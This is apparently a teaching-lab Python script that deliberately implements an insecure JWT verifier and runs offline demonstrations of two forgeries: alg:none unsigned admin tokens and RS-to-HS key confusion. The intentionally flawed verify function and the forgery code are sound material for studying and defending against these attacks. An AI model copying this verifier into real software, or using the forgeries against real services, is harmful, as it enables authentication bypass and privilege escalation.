#!/usr/bin/env python3
"""
❌ VULNERABLE JWT verification — LAB ONLY. Pure Python 3 stdlib (hmac/hashlib/base64/json), offline.

JWT ATTACKS. The verifier trusts the token's own `alg` header and does two unsafe things:
  (1) accepts alg:"none" (no signature) — forge any claims, and
  (2) when alg is HS256 it verifies with a key it treats as an HMAC secret — but the server's PUBLIC
      RSA key is well-known, so an attacker signs an HS256 token using the public key bytes as the HMAC
      secret (classic RS→HS confusion).
Both are real, runnable here with a toy public key.

Backs ../../JWT-Attacks.md.  Run:  python3 vulnerable_verify.py
"""
import base64, hmac, hashlib, json


def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=")
def b64u_dec(s): return base64.urlsafe_b64decode(s + b"=" * (-len(s) % 4))

# server's RSA public key is NOT secret (published in JWKS). Modeled as known bytes.
RSA_PUBLIC_KEY = b"-----PUBLIC-KEY-well-known-abcdef-----"


def make_token(header, payload, secret=b""):
    h = b64u(json.dumps(header, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = h + b"." + p
    if header.get("alg") == "none":
        sig = b""
    else:  # HS256
        sig = b64u(hmac.new(secret, signing_input, hashlib.sha256).digest())
    return (h + b"." + p + b"." + sig).decode()


def verify(token):
    h_b, p_b, s_b = token.encode().split(b".")
    header = json.loads(b64u_dec(h_b)); payload = json.loads(b64u_dec(p_b))
    alg = header.get("alg")
    if alg == "none":                       # BUG 1: accepts unsigned tokens
        return True, payload
    if alg == "HS256":                      # BUG 2: uses the public key as an HMAC secret
        expected = b64u(hmac.new(RSA_PUBLIC_KEY, h_b + b"." + p_b, hashlib.sha256).digest())
        return hmac.compare_digest(expected, s_b), payload
    return False, None


if __name__ == "__main__":
    print("[1] alg:none forgery (admin claim, no signature):")
    t = make_token({"alg": "none", "typ": "JWT"}, {"user": "attacker", "role": "admin", "k": "CANARY-7F3A"})
    ok, claims = verify(t); print(f"    accepted={ok} claims={claims}")

    print("\n[2] RS→HS confusion (sign HS256 with the PUBLIC key as the secret):")
    t2 = make_token({"alg": "HS256", "typ": "JWT"}, {"user": "attacker", "role": "admin"}, secret=RSA_PUBLIC_KEY)
    ok2, claims2 = verify(t2); print(f"    accepted={ok2} claims={claims2}")

    print("\n[=] EVIDENCE: VERIFIED (lab) — forged admin tokens accepted via alg:none and RS→HS confusion.")
    print("    Trusting the token's own alg header = JWT auth bypass (CANARY-7F3A).")
